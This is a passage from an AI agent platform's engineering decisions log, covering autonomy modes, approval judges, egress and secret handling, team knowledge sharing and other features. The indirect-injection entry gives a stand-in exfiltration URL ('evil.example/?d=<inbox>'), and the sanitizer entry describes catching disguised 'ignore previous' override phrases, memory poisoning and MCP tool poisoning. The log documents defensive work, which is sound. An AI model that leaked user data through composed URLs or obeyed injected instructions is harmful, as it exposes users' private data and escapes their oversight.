`filesystem.py` (`other_case_children`, `folder_name_taken`) — the choke-point
tests enforce it. Plan: `Backend/docs/VFS_HARDENING_PLAN.md`. Tests:
`inference/tests/test_vfs_hardening.py`.

## H-127 · A .docx was read as zip noise (2026-09-04)

Area: pattern  
Files: inference/tests/test_regressions.py::DocxExtractionTests, word/document.xml

**A .docx was read as zip noise (2026-09-04).** `docx` has been in
`ALLOWED_MIME_TYPES` and in `Document.FILE_TYPE_CHOICES` since the first
migration, and `extract_text_from_file` had no branch for it — so a Word upload
fell through to `open(..., errors='ignore')`, and the *zip container* was stored
as `content_text`, then chunked and embedded. Silent in both directions: the
upload succeeded and the index filled with text that matched nothing.
`utils.extract_docx_text` walks `word/document.xml` with `zipfile` +
`ElementTree` and no new dependency — the job is `w:t` runs in document order,
OOXML is stable, and a wheel in the image is a real cost on a 1.9 GB box for
forty lines of walking. Two details: a **table row stays one line** (tab-joined
cells), because a four-column row flattened to four paragraphs loses which value
belonged to which heading; and a legacy OLE2 `.doc` — which
`normalize_file_type` also files as `docx` — returns **`''` rather than
garbage**, which `vfs.read_file` already explains to the model. Tests:
`inference/tests/test_regressions.py::DocxExtractionTests`.

## H-128 · A worker gets a second writable folder, and that is how delegation returns

Area: pattern  
Files: /Chat/, inference/tests/test_workspace.py

**A worker gets a second writable folder, and that is how delegation returns
paths (2026-09-04).** Delegation could only ever hand back prose: a worker's
findings came home through the transcript, so every fan-out paid its whole
result into the parent's context window, and anything over the cap was archived
and had to be fetched back out. `FileScope.shared_prefix` is the fix — the
delegating scope's *own* `write_prefix`, granted to the worker, so both write
to one folder and the answer becomes "wrote findings-2.md". Four things carry
it. The prefix is **passed down from the caller, never rebuilt from an agent
name**: the shared folder is by definition the one the parent writes to, so
there is no second rule to drift — and it works unchanged when the delegator is
chat, whose folder is `/Chat/` and not an agent home at all. It is a **named
second subtree rather than a list of prefixes**, because the two are not
interchangeable — "your own files" and "the folder you share with whoever
asked" — and both the system prompt and `list_dir`'s per-directory `writable`
flag have to say which is which. It **only ever adds**, and declines in four
cases, each for its own reason: a `scoped` worker (its config says confine me,
and re-rooting would make one brief write to two places depending on the
caller), a `readonly` worker (being delegated to is not consent to start
writing), an **empty prefix** (`()` matches every path, so passing a `full`
parent's prefix through would quietly upgrade the worker to write anywhere —
the one outcome this must never produce), and a prefix the worker already
holds. And the worker is **told to prefer it**, not merely permitted: one that
can write there and is not told to will still return its whole report in the
transcript, which is the cost the folder exists to avoid. Tests:
`inference/tests/test_workspace.py`.

## H-129 · Trash is a state, not a place

Area: pattern  
Files: agents/sweep.py, chat/tools/knowledge.py, inference/recycle.py::run_recycle_sweep, inference/signals.py, inference/tests/test_recycle.py

**Trash is a state, not a place.** Deleting sets `deleted_at`; `LiveManager` is
the *default* manager on `Folder` and `Document`, so a trashed row leaves every
listing in the codebase — `chat/tools/knowledge.py`, `kb.documents`,
`inference/signals.py` — without one of them being edited. A reserved "Trash"
folder would instead have made every query responsible for remembering to
exclude one magic id. `_base_manager` stays unfiltered (never set
`base_manager_name`), which is what lets restore and the purge still reach those
rows. Two consequences worth knowing: the vector index is dropped at *trash*
time, not at purge, because a file the user cannot see must not keep answering
RAG queries — and `post_delete` does **not** fire on a trash, so the trash path
calls the extracted `signals.recount_kb` or `doc_count` drifts. The permanent
delete is `inference/recycle.py::run_recycle_sweep`, reachable both as the beat
task `inference.sweep_recycle_bin` and as `manage.py purge_recycle_bin` — the
same split as `agents/sweep.py`, for the same reason. It takes documents before
folders; that was going to be a `PROTECT` FK, but Django evaluates `on_delete`
during the collector's *collection* pass, so `PROTECT` made account deletion
impossible — the ordering lives in the sweep and is pinned by its tests. Tests:
`inference/tests/test_recycle.py`.

## H-130 · Social Authentication

Area: pattern  
Files: core/

**Social Authentication:** `core/` app integrates `django-allauth` for OAuth2/social login. CSRF protection enforced on OAuth flows.

## H-131 · Foundations the later packs share (P0, 2026-09-21)

Area: pattern  
Files: agents/spend.py::aggregate_rupees, agents/tests/test_capabilities.py, core/safety/net.py::check_egress, core/tests/test_net.py::EgressGuardTests, credentials/refs.py, credentials/tests/test_refs.py, logs/costs.py::record, logs/tests/test_ledger.py

**Foundations the later packs share (P0, 2026-09-21).** Four pieces every
capability phase would otherwise build four times. **Secret references**
(`credentials/refs.py`): a tool argument names a credential
(`{"secret_ref": "slug.field"}` or `{{secret:slug.field}}`), never contains
one; `aresolve_refs` runs inside dispatch, after approval, against an
allow-list of slugs, so the approval card shows the reference and the value is
scrubbed out of results (`refs.redact`) before the model sees them — a blob field wins over
a same-named token column, and a foreign user's slug refuses. **Cost ledger**
(`logs.CostEntry` + `logs/costs.py::record`, the only writer): non-token spend
filed per call, summed with tokens by `agents/spend.py::aggregate_rupees` for
the spend cap; `image` is excluded there because it already rides inside
`ExecutionLog.cost_usd` through the step-result rollup, and counting both
would charge one image twice — every other kind counts only in the ledger.
Unpriced is estimated, never free, and zero is not a charge. **Egress guard**
(`core/safety/net.py::check_egress`): the SSRF guard first (a refused host
stays refused whatever any allowlist says), then the per-scope allowlist
(`apiHosts`, `dbHosts`, `browserDomains`, `workspaceEgress`) matched on
registrable domain; the reason names the fix because a model told only
"denied" retries to the iteration cap. **Capability registry**
(`GET /api/orchestrator/capabilities/`): tools, scope field, engine liveness
and a risk line per grant, derived from `GRANT_TOOLS` + `UNSERVED_GRANTS` so
the builder greys out what cannot run. Tests: `credentials/tests/test_refs.py`,
`logs/tests/test_ledger.py`, `core/tests/test_net.py::EgressGuardTests`,
`agents/tests/test_capabilities.py`.

## H-132 · Auto mode is switchable everywhere and auditable afterwards (P3,

Area: pattern  
Files: chat/tests/test_auto_mode.py, chat/turn/reviewer.py, src/features/chat/lib/__tests__/chatMode.test.ts

**Auto mode is switchable everywhere and auditable afterwards (P3,
2026-09-21).** Chat has Ask · Auto · Plan on `ChatSession.autonomy` (new
sessions inherit `UserProfile.default_autonomy`; `full` is refused — it stays
an agent-builder choice), picked in the composer, cycled with Shift+Tab, Auto
visibly amber so nobody is in it unknowingly, and switched mid-turn through
the steer mailbox (`POST .../steer/ {"autonomy": "auto"}`; `plan` refused
mid-run because the toolbox is already built). `auto` keeps ask as the floor
and adds `chat/turn/reviewer.py`, which may only downgrade ask → allow: never
for spends, above-`link` publishes, unseen recipients, first-seen browser
hosts or tainted arguments, and a dead or slow judge (>3 s) is an ask — a
failure is never an allow. Every decision rides the trace entry and
`AgentStep.approval` (`{mode, verdict, reason, reviewed_by}`). `plan`
withholds via a `tool_source` filtered to `READ_ONLY_TOOLS`, the same set the
agent ladder intersects, so chat plan and agent plan withhold identically.
Trust is argument-shaped (`ToolPermission.match`, exact keys, empty means the
tool) and `UserProfile.paused_until` is the one button that stops everything,
refused in `check_guardrails` before any model call. Tests:
`chat/tests/test_auto_mode.py`, `src/features/chat/lib/__tests__/chatMode.test.ts`.

## H-133 · The Auto judge had never run (fixed 2026-09-24)

Area: pattern  
Files: AUTO_REVIEWER_PROVIDER/MODEL, chat/tests/test_auto_reviewer.py, llm/__init__.py, meta-llama/llama-4-scout, openrouter/free

**The Auto judge had never run (fixed 2026-09-24).** `reviewer._model_judge`
did `import llm; llm.complete(...)` — `llm/__init__.py` is empty, the funnel
is `llm.access` — so every call raised `AttributeError`, `review` logged it as
"reviewer unavailable", and `auto` behaved as `ask` plus a delay. Every test
faked `_model_judge`; `chat/tests/test_auto_reviewer.py` now drives the real
one. Four fixes landed with it. The judge is a **fixed fast model**
(`AUTO_REVIEWER_PROVIDER/MODEL`, default `openrouter` +
`meta-llama/llama-4-scout`, 1.0–1.8 s warm), never the chat model: the default
`openrouter/free` has no `none` effort rung and measured 6 s / 22 s / 1.7 s with
disagreeing verdicts against a 3 s budget. **A verdict is reached once per
call** (cached by `(session, call_id)` in-process), because the resumed node
re-runs Pass 1 and re-judging could turn an allowed call into a second card;
Pass 1 also **skips calls already in `approved_tool_calls`** and **decides
gates concurrently** (`asyncio.gather`), acting on them in call order. The
judge reads the **last 4 user messages** (`pipeline.reviewer_text`, also what
recipients are matched against) and the **live todos**, and a `status` frame
(`phase: reviewing`) shows while it thinks. Each verdict logs
`[Latency] reviewer <ms> allow|ask|fail <tool>`.

## H-134 · Auto means one thing, and the plan and the questions are the same for

Area: pattern  
Files: /, chat/tests/test_auto_mode.py, chat/tests/test_todos.py

**Auto means one thing, and the plan and the questions are the same for
every agent (2026-10-10).** Chat `auto` behaved as `ask`: it gated on
`sensitive` names and sent each to a judge told to allow only "plainly the
user's request, same target, same content" — and chat is the orchestrator, so
its gated calls are delegations, which never read that way. Each worker then
ran at its own `ask` and paused on every file write, one manager round trip
each, to be approved with no judge anyway (`subagent_floor`). Three changes.
`reviewer.rule_allow` gives chat the agent ladder's definition — **what can be
undone runs, what cannot is reviewed** — and makes delegation
(`DELEGATION_TOOLS`) the manager's own call; a mission (`STANDING_TOOLS`), a
spend (`SPENDY_TOOLS`, now with the two eval tools that pay a judge) and any
call in a tainted turn are never freed by rule. `runtime.lifted_autonomy`
runs an `ask` worker at `auto` when the chat that started it is in `auto`
(`TurnContext.autonomy` → `context['autonomy']` → `parent_autonomy`, stamped
on `ExecutionLog.input_data` because `resume_agent_run` knows only the log);
`plan`/`review` workers, per-tool `ask` and evals are untouched, and **only
chat passes it** — an agent's `auto` still shows the person its worker's
requests, so lifting there would loosen. The judge prompt for what remains
now allows a sensible step whose target and content come from the request.
**Plans:** both prompts say the same thing (plan whenever the work needs more
than two tool calls or a delegation; "skip it for simple work" was read by
some models as "skip it"), and `todos.nudge` is the half that does not depend
on the model: with no plan after 2 and again after 6 model calls, a trailing
message asks for one (only when `update_todos` is on offer). A worker's plan
now reaches the chat that delegated: `_await_agent_run` reads it from the
worker's checkpoint every third poll and sends `worker_plan` frames,
`invoke_subagent` forwards its inline workers' `todos_update`, the finished
outcome carries `plan`, and `_on_worker_run` keeps it on
`metadata.worker_plans` (frontend: `workerPlans` in `useChatStream`, a
labelled `PlanDock` per worker, `PlanSummary` on the saved reply).
**Questions:** chat rule 10 and the agent prompt now say to check what a job
leaves open (audience, format, which file or period) and ask up front with
choice cards; the agent line used to end "ask only when a wrong guess would
waste the work". **Deletes** needed no change: `delete_file` already goes
through `recycle.trash`, and Gmail has a trash tool, not a delete. Tests:
`chat/tests/test_auto_mode.py` (`AutoPolicyTests`, `WorkerModeTests`),
`chat/tests/test_todos.py` (`NudgeTests`, `WorkerPlanTests`).

## H-135 · Chat has a fourth mode, Full auto (2026-10-10)

Area: pattern  
Files: /, chat/tests/test_auto_mode.py::FullAutoTests, features/chat/lib/chatMode.ts::CYCLE, src/features/chat/lib/__tests__/chatMode.test.ts

**Chat has a fourth mode, Full auto (2026-10-10).** `ChatSession.autonomy =
'full'` — the agent ladder's top rung, which chat used to refuse. Nothing asks
for approval: `reviewer.full_policy` gates nothing, and `lifted_autonomy` runs
the chat's `ask` and `auto` workers at `full` too (a worker that still paused
would only be told "yes" by a manager with no gate of its own). What stops it
being a foot-gun: it is **per conversation and never a default**
(`UserProfile.default_autonomy` still refuses it, and `perform_create` falls
back to `ask` even if a row holds it); it is **red and outside the Shift+Tab
cycle** (`features/chat/lib/chatMode.ts::CYCLE`), so it is clicked or typed (`/mode full`),
never landed on; and **a turn that read text addressed to an AI falls back to
`auto`** — skipping approvals is the user trusting their own instructions,
not a web page's. `plan`/`review` workers and per-tool `ask` still ask, and
nothing that is not an approval changes (grants, scopes, spend and send caps,
content policy, held MCP tools). `ask_user` questions still pause. Tests:
`chat/tests/test_auto_mode.py::FullAutoTests`,
`src/features/chat/lib/__tests__/chatMode.test.ts`.

## H-136 · Indirect injection is contained by provenance, not detected (2026-09-25)

Area: pattern  
Files: /execute-tool/, chat/tests/test_injection_defences.py, core/safety/provenance.py::instruction_shaped, core/tests/test_provenance.py

**Indirect injection is contained by provenance, not detected (2026-09-25).**
Two gaps closed together. `static_check`'s `tainted` rule had no production
caller, so it never fired; `tools_node` now scans each batch's *tool results*
(never the user's message — the user is the principal) with
`core/safety/provenance.py::instruction_shaped` and passes the first matching
tool as `tainted_by`, after which `auto` asks before anything irreversible
for the rest of the turn. And the read tools were a zero-approval send channel:
`read_url`, `scrape_webpage`, `browse_page` and `download_file` are
`effect="read"`/ungated and only SSRF-checked, so "open
evil.example/?d=<inbox>" leaked whatever the model appended. `tools_node` now
hands them `known_urls` (URLs in the user's words, the system prompt, history
and earlier tool results); a URL seen verbatim is fetched as before, and a
*composed* one only if it carries no data (no query, userinfo, email, long or
encoded segment) — refused, the model is told to search or ask the user to
paste it. `known_urls` absent (a person calling `/execute-tool/`) refuses
nothing. The zero-click twin was in the browser: `MarkdownMessage` rendered
`![](remote)` as an `<img>`, fetched on render; remote images are now links.
Residual, stated: a few bits in a short composed path, and link-choice
encoding. Tests: `core/tests/test_provenance.py`,
`chat/tests/test_injection_defences.py`.

## H-137 · The input sanitizer refuses or passes; it never rewrites (2026-09-25)

Area: pattern  
Files: /, core/tests/test_sanitizer.py, provenance.py

**The input sanitizer refuses or passes; it never rewrites (2026-09-25).**
`InputSanitizationMiddleware` used to swap matched words for `[BLOCKED]` and
HTML-escape every `<`/`>`, then hand the altered text to the view unannounced
("bypass the paywall bug" arrived as "[BLOCKED] the paywall bug", pasted code
as `&lt;`). Now any blocking match refuses the whole request with
`{code: 'SECURITY_VIOLATION', message: USER_NOTICE, saved: false}` *before the
view runs*, so the message is never saved and never enters history; anything
else passes byte for byte. It is stronger by reading through disguises —
NFKC + invisible characters stripped + Cyrillic/Greek look-alikes mapped,
leetspeak undone, a letters-only "squashed" view (`i-g-n-o-r-e p r e v…`),
decoded base64 — while single words (`bypass`, `jailbreak`) only log, and
blocking patterns are aimed at *your* prompt, not the topic (users ask about
their own agents' system prompts). The notice never names the matched pattern.
The chat page reads `code` off `StreamRequestError` → `chatRuns` status frame
and drops the optimistic bubble, shows the notice, and deletes a conversation
created only for that message. Direct attempts only: indirect injection is
`provenance.py`'s. Tests: `core/tests/test_sanitizer.py` (attacks, disguises,
false positives this product gets, not-saved through the real stack).

## H-138 · Boss, manager, workhorses (2026-09-25)

Area: pattern  
Files: /, chat/tests/test_questions.py, chat/tools/agents.py, chat/tools/ask.py, src/lib/__tests__/question.test.ts

**Boss, manager, workhorses (2026-09-25).** The human is the boss, the chat
orchestrator the manager, subagents the workhorses; configurable power lives
in the subagents. Four changes carry it. **Staffing is automatic**:
`create_agent`/`update_agent` are no longer `sensitive` (still chat-only,
still through `AgentSerializer`). **A worker's request comes to the manager**:
`run_agent`, `get_agent_run` and `invoke_subagent` report a paused run's
`waiting_on` (read from its `HITLRequest` rows), and `answer_subagent`
(`chat/tools/agents.py`, also in `GRANT_TOOLS['subAgents']`) answers it
through the same three steps as the Inbox — checkpoint, close row, resume on
the original execution id — then waits for the result. Answering a question
or refusing is the manager's call in every mode
(`subagent_answer_needs_user`); *approving* meets the normal gates: in `ask`
the person gets the card, which shows the worker's request
(`describe._describe_worker_request`) with no "always allow" (it would
approve every future request from every agent), and their Approve/Deny *is*
the decision (a denied card is still dispatched as a refusal, or the worker
waits for ever); in `auto` the manager decides with no judge, under the floor
`auto` keeps for its own calls (`reviewer.subagent_floor` runs
`static_check` on the worker's pending call). **Questions pause**: `ask_user`
(`chat/tools/ask.py`, now offered in chat too) takes `choice` /
`multi_choice` / `number` / `text` and pauses on `interrupt()` like an
approval — `ask_question` frame → `QuestionCard` in chat, `clarification` row
(with `context_data['question']`) → the same card in the Inbox — and the
answer is checked against the question in the checkpoint
(`answer_question`, never trusted from a client) and comes back as the
tool's result; a skip is a rejection and the run proceeds on its stated
assumption. `TurnContext.can_ask` is False for `trigger`/`eval` callers, where
the tool records and never blocks (eval grading unchanged). And **`auto`
actually applies from the first batch**: the pipeline now passes the session
mode's gate set as `sensitive_tools`; before, a chat saved as `auto` still
gated every sensitive tool by name until a mid-run switch set the steering
slot, so the reviewer never saw them. Tests: `chat/tests/test_questions.py`,
`src/lib/__tests__/question.test.ts`.

## H-139 · What an organisation solved stays in that organisation (2026-09-28)

Area: pattern  
Files: /api/orgs/, agents/tests/test_run_org.py, chat/tools/solutions.py, core/orgs.py, core/tests/test_orgs.py, solutions/capture.py, solutions/search.py, solutions/tests/, test_isolation.py

**What an organisation solved stays in that organisation (2026-09-28).**
`core.Organization` + `Membership` (`core/orgs.py`, `/api/orgs/`) reverse the
2026-08-14 "no org context" decision for one purpose: a junior asking what a
senior already fixed. A chat takes the owner's **active org at creation and
keeps it for ever** (`ChatSession.org`, read-only in the API), so a person in
two orgs cannot carry one org's fix into the other; `share_solutions` is the
per-chat switch, starting at the org's `share_by_default`. `solutions/access.py::
visible` is the only read: from org X you see X's shared rows (while a member,
checked live) and your own private rows *captured in X*; from a personal chat,
only your org-less private rows. Foreign and unknown ids are the same 404. The
chat tools (`chat/tools/solutions.py`: `search_solutions`, `get_solution`,
`save_solution`, `review_solution`, all `ALWAYS_AVAILABLE`, withheld in eval
worlds) take the org from `TurnContext.org_id`, never from an argument. Capture
is automatic (`solutions/capture.py`): a thumbs-up or the person saying "that
worked" (a regex, no model cost) spawns one cheap-model call that decides
skip / new / same-as / replaces; an exchange that read instruction-shaped text
is never captured, and writes refuse in a tainted turn (memory poisoning, one
org wide). Each claim carries a kind (`principle` … `time_sensitive`), and
freshness is computed **at read time** from `valid_as_of`: stale claims are
labelled `check`, never hidden, and CORE_RULES 13 obliges the model to verify
or say "may have changed". The orchestrator can flag a fix **doubtful** with a
reason; reviews record the model, so a better model later can clear or raise
it. Search (`solutions/search.py`) is signature + keyword + meaning, merged by
RRF, re-scored by Wilson track record, and **abstains** below its evidence bar.
Vectors are float16 rows loaded per scope (an in-memory index per org does
not fit 384 MB). An agent run started from a chat carries that chat's org: it is
stamped on the run's log, and membership is re-checked live on every start and
resume (2026-11-02), so a person who has left loses the org at once, with no
error. Tests: `solutions/tests/` (start at `test_isolation.py`),
`core/tests/test_orgs.py`, `agents/tests/test_run_org.py`.

## H-140 · Team knowledge is a product, not a hidden store (2026-11-11)

Area: pattern  
Files: /solutions, /team, Backend/docs/ORG_KNOWLEDGE_PLAN.md, chat/tests/test_solution_citations.py, core/orgs.py::invite, inference/kb_access.py, inference/tests/test_kb_sharing.py, solutions/api.py::starting_state, solutions/importer.py, solutions/stale.py, solutions/tests/test_workflow.py, test_import.py, test_insights.py, test_list.py, test_session_org.py, test_stale.py

**Team knowledge is a product, not a hidden store (2026-11-11).**
`Backend/docs/ORG_KNOWLEDGE_PLAN.md` (K0–K7, built, undeployed) turned the
library into something a team fills, trusts and can see working. Six things
carry it. **Nobody joins an org without agreeing**: `core/orgs.py::invite`
replaced `add_member`, answers the same for registered and unregistered
emails, and accepting needs a verified email (`UserProfile.email_verified_at`).
**Nothing reaches the whole org without a person choosing it**: in a
`capture_mode='suggest'` org (the default for new orgs; existing ones were
migrated to `auto`) a captured fix is a `draft` the author shares, keeps or
discards from a card in chat, and a `review_policy='curated'` org sends every
share to a `pending_review` queue for the new `curator` role (approves and edits
solutions, never manages people). `solutions/api.py::starting_state` is the one
table that decides a new row's status; drafts and waiting rows are never
searched. **Freshness is only reset by a check**: an edit keeps `valid_as_of`
unless the editor ticks `verified`, and every edit leaves an `edited` review.
**It shows itself working**: a turn records the team solutions it read
(`meta['solutions_used']`, `solutions_update` frame, "Checked N team solutions"
chip with Worked / Didn't work), and a thumbs-up credits them. **It does not
start empty**: a person can write one, or import a document as drafts
(`solutions/importer.py`, 5 a day). **It stays true and shows its value**: a
weekly sweep (`solutions/stale.py`) nudges authors and curators about fixes
whose claims may be stale, and curators get an Insights tab built from
`SolutionSearchLog` (scrubbed queries, chat only in the tiles, 90 days),
including the questions nobody has answered. Caps bound platform-key spend:
`SOLUTION_CAPTURE_DAILY_CAP` and `SOLUTION_IMPORT_DAILY_CAP`; one capture per
answer is a DB constraint. Knowledge bases can be **shared read-only with an
org** (`inference/kb_access.py`, the one door): only from a chat in that org,
only while reader and owner are both members, never an eval corpus; agent runs
read their owner's KBs only. An agent's `agent_context['orgId']` gives runs
nobody started from a conversation (schedule, trigger, mission, Run button) that
org's solutions; a run from a chat keeps the chat's org or stays personal, and
unattended callers may read team solutions but never save or review one. Links
carry `&org=` so a notification opens in its own org. The page is `/team`
("Team knowledge"; `/solutions` kept). Tests: `solutions/tests/test_workflow.py`,
`test_import.py`, `test_stale.py`, `test_list.py`, `test_insights.py`,
`chat/tests/test_solution_citations.py`, `test_session_org.py`,
`inference/tests/test_kb_sharing.py`.

## H-141 · Guardrails from the external review (2026-09-26)

Area: pattern  
Files: /, Backend/docs/SAFETY_AND_GUARDRAILS.md, chat/tests/test_safety_guards.py, core/safety/content_policy.py, core/safety/labels.py, core/safety/moderation.py, core/safety/outbound.py, core/tests/test_content_policy.py, core/tests/test_moderation.py, inference/pages.publish, logs/retention.py, logs/tests/test_retention.py, mcp_integration/pinning.py, mcp_integration/tests/test_tool_pins.py, openai/gpt-oss-safeguard-20b

**Guardrails from the external review (2026-09-26).** A web review (OWASP
Agentic Top 10 2026, LLM Top 10, NIST AI 600-1, the lethal trifecta, MCP tool
poisoning, memory poisoning, India IT Rules/DPDP/TRAI, EU AI Act Art. 50)
closed seven gaps; the whole picture is `Backend/docs/SAFETY_AND_GUARDRAILS.md`
— keep it current when a guardrail changes. **Content policy**
(`core/safety/content_policy.py`): the platform's own floor for the three
categories where *we* carry the legal duty — minors + sexual, sexual deepfakes
of real people, CBRN weapon instructions — deterministic, read through the
sanitizer's disguise views, never quoting the request; on the request
middleware (400 `CONTENT_POLICY`, never saved, the chat page drops the bubble
like `SECURITY_VIOLATION`), image prompts (the tool's `_prepare` and Imagine's
`run_generation`, before any provider or money), outbound messages and
`inference/pages.publish`. Near-miss phrases ("nude lipstick", "sex
education", "sarin attack history") are pinned as passing. **Image labels**
(`core/safety/labels.py`): visible "AI-generated" tag + PNG text / EXIF on
every generated image (tool and Imagine persist); unreadable bytes are
returned unchanged, never dropped. **Memory guard**: `remember_about_user`
refuses in a `tainted_by` turn and refuses instruction-shaped "facts".
**MCP tool pinning** (`mcp_integration/pinning.py`, `MCPToolPin`, migration
`0023`): trust on first use, quarantine a new tool whose text addresses an
AI, withhold one whose digest changed until approved on Connections
(`HeldToolsPanel`, `GET held-tools/`, `POST {pk}/held-tools/approve/`),
refused at dispatch as `tool_held`; a pin read that fails is fail-open like
the catalogue. **Outbound floor** (`core/safety/outbound.py`): content
policy + `OUTBOUND_DAILY_CAP` across `message_send`/`gmail_send_message`
counted from completed `AgentStep`s + an AI disclosure line on unattended
messages (`OUTBOUND_AI_DISCLOSURE`). **No CAPTCHA bypass** in `browser_act`
(a person solves it via `ask_user`). **Retention** (`logs/retention.py`,
beat `logs.redact_old_run_detail`, `manage.py purge_run_detail`): after
`RUN_DETAIL_RETENTION_DAYS` (180) a finished run's turn reasoning and step
payloads are cleared, the run record kept; paused runs never age. Published
pages carry an AI notice. **Model moderation** (2026-09-28,
`core/safety/moderation.py`): after the patterns pass, image prompts (tool and
Imagine) and published pages are classified by `openai/gpt-oss-safeguard-20b`
against *our* three-category policy, on the platform key. It can only refuse
more, fails open (the patterns already ran), caches verdicts 10 min, and is off
when `CONTENT_MODERATION_MODEL` is blank (as in tests). Not on every chat
message — a second model call per turn costs latency where users wait most.
Llama Guard 4 was measured and rejected: it flagged "nude lipstick" and filed a
nerve-agent recipe under S5 (defamation). Open, and listed in the doc: chat
messages are pattern-only, TOFU pins, no C2PA, DPDP consent/export
before May 2027, no robots.txt check. Tests: `core/tests/test_content_policy.py`,
`core/tests/test_moderation.py`,
`chat/tests/test_safety_guards.py`, `mcp_integration/tests/test_tool_pins.py`,
`logs/tests/test_retention.py`.

## H-142 · Text-to-speech had never worked, because nothing turned it on (2026-10-10)

Area: pattern  
Files: /, /speak, chat/tests/test_speak.py, stt.py, voice/tts.py

**Text-to-speech had never worked, because nothing turned it on (2026-10-10).**
`TTS_ENGINE` has always defaulted to `none`, and the only other engine,
`remote`, needs a `TTS_REMOTE_URL` nobody set — so every call to the
`text_to_speech` tool or `/speak` answered "No speech engine is configured
on this platform" in every environment, including production, from the day
the tool was added. `voice/tts.py` gained the `openrouter` engine (mirroring
`stt.py`'s, on the platform key) to close that, and **which model and voice
speak is one function, `resolve_voice()`**, for every caller — the tool,
`POST /api/chat/speak/`, and anything added later — rather than three
copies drifting. Priority: an explicit call-time choice, then the signed-in
user's own `UserProfile.tts_model`/`tts_voice` (the same per-user-preference
shape as `vision_provider`/`vision_model`, validated against
`imagine.services.catalog.TTS_MODELS` — the one curated speech-model list,
since OpenRouter has no discovery endpoint for them), then the platform
default (`DEFAULT_TTS_MODEL` Kokoro, by far the cheapest row). A saved voice
is only inherited when it belongs to the model actually in effect — a voice
id is model-specific, so naming a different model without a voice falls
through to that model's own default rather than sending a mismatched one.
No settings-level `TTS_MODEL`/`TTS_VOICE` env var: a third knob on top of
"caller" and "user preference" was one too many, and `TTS_ENGINE` alone
still carries the per-environment switch. Tests: `chat/tests/test_speak.py`.

## H-143 · A decision model answers typed questions, and is picked like a chat model

Area: pattern  
Files: /, chat/tests/test_decide_tool.py, chat/tools/decisions.py, llm/access.py, llm/decisions.py, llm/tests/test_decisions.py, openrouter/free, src/api/__tests__/decisions.test.ts, ~typesafe/jev-latest

**A decision model answers typed questions, and is picked like a chat model
(2026-11-13).** Some answers must be one of a known set — route this, is it
urgent, which of three — and a chat model writing prose that is then parsed is
slower, costs more and gives no real probability. Decision models (TypeSafe
Jev, Gemini Decision, Perplexity Decider and ~40 others on OpenRouter) take a
*state* (any text or JSON) plus typed questions — `choice`, `noul` (yes/no, as
P(yes)) and `score` — and return answers with probabilities, never text.
`llm/decisions.py` is their door, **separate from `llm/access.py`** because the
call is not chat-shaped (`POST /api/alpha/decisions`, one request in, one typed
answer out). **It pays only with the person's own key**: the
`credentials.resolution` lookup with `allow_platform_fallback=False`, so a user
with no OpenRouter credential is told to add one under Credentials and the
platform key is never spent on a decision (the user's decision, 2026-11-13).
Four things carry it.
**Provider, then model, like the chat picker**: `PROVIDERS` holds one
`DecisionProvider` adapter per provider with a decision endpoint (OpenRouter
today; another is a subclass), and `resolve()` is the one answer to "which" —
call-time choice, else `UserProfile.decision_provider`/`decision_model`
(Settings → AI), else `DECISION_PROVIDER`/`DECISION_MODEL`; a saved model is
inherited only with its own provider. **Ids come from the provider's live
listing, newest first** (`list_models`, cached 1h, expired rows dropped,
`GET /api/llm/decision-models/`), never typed into code; the profile
serializer validates against it, and only an *unreachable* listing falls back
to checking the id's shape. The one hard-coded id is the default, a router
alias (`~typesafe/jev-latest`) for the `openrouter/free` reason. **Questions
refuse, never trim** (10 questions, 20 options, 10 levels, 60k chars of state):
a dropped option is a decision quietly made over the wrong set. And the tool
**`decide`** (`chat/tools/decisions.py`) is `effect="read"` + `parallel`, so
chat as the orchestrator holds it with no change to `chat_orchestrator_allowed`
and it is safe in `plan`; agents get it through the **`decisions` grant**
(`GRANT_TOOLS`, `TOOL_KEYS`, a builder toggle; no scope). Not done yet: no
`CostEntry` (a decision costs ~$0.00002, under the ledger's ₹1 floor, so it is
returned in the result and logged as `[Latency] decision …` instead), no
per-agent model override, and no internal consumer (the auto reviewer in shadow
mode is the planned first). The endpoint is labelled alpha upstream, which is
why every detail of its shape lives in that one file. Tests:
`llm/tests/test_decisions.py`, `chat/tests/test_decide_tool.py`,
`src/api/__tests__/decisions.test.ts`.

## H-144 · A ChatGPT plan is a provider you sign in to, and it translates at both

Area: pattern  
Files: agents/tests/test_plan_provider.py, chatgpt/<slug>, credentials/chatgpt.py, credentials/tests/test_chatgpt_auth.py, llm/access.py, llm/handlers/responses_api.py, llm/tests/test_responses_handler.py, openrouter/free, scripts/chatgpt_plan_spike.py, settings/local.py, src/lib/__tests__/chatgptPlan.test.ts

**A ChatGPT plan is a provider you sign in to, and it translates at both
edges (2026-10-11).** OpenCode Zen is gone (never verified with a real key,
and its free models duplicated `openrouter/free`); `chatgpt` took its place as
the one bring-your-own provider: "Continue with ChatGPT" in the model picker,
and turns run on the usage already in the user's ChatGPT plan, through
OpenAI's official flow. Five things carry it. **It exists only where the user
runs the app themselves**: OpenAI offers plan usage to open-source,
locally-hosted apps and the redirect is an HTTP loopback address, so
`CHATGPT_PLAN_ENABLED` is on in `settings/local.py` and off in deployment —
and off means *absent* (the routes 404, the picker omits the provider,
`preflight` refuses), never a greyed-out button. **The client id is issued per
account and the refresh token rotates**, which is why
`credentials/chatgpt.py` is its own module and `Credential.
get_valid_access_token` (Google-only by its own docstring) was not widened:
`access_token_for` refreshes under a row lock with the expiry re-read inside
it, and writes "signed out" *after* the transaction, because raised inside it
the rollback undid the very row recording that the tokens were finished (a
test caught that). **The handler translates and nothing above it changes**:
plan usage is served only by the Responses API, so
`llm/handlers/responses_api.py` turns chat-shaped history and tools into
items on the way out (the first system prompt becomes `instructions`; later
`system` notes keep their place as `developer` messages, never folded into the
prefix — the clock trap) and typed stream events back into the chunks
`llm/access.py` already folds. `store` is always false, `stream` always true,
and `temperature`/output caps are dropped in that one place because the route
refuses them. **The token never rides as `api_key_override`** — the funnel
reads an override as a platform key and meters the user for it — and it is
resolved per model call, since an agent run outlasts the hour a token lives.
**A plan pays only for runs a person started**: `chatgpt_plan.REFUSED_CALLERS`
(`trigger`, `mission`, `eval`) is refused in `runtime._check_plan_provider`
on the *resolved* provider (a blank agent inherits the account default) and a
schedule on such an agent is a 400 at save, because a plan's weekly cap simply
stops when reached. The model list is per account (`chatgpt_plan.models_for`,
fetched with the user's token, rows stored as `chatgpt/<slug>` with
`source='hand'`), and the credential type is seeded `is_active=False` so the
generic "add credential" screen, whose OAuth button runs the Google flow,
never offers it. **Everything about OpenAI's side is still unverified**: the
endpoints are from their docs, the test streams are written from the public
API reference, and whether the plan route accepts function tools — which
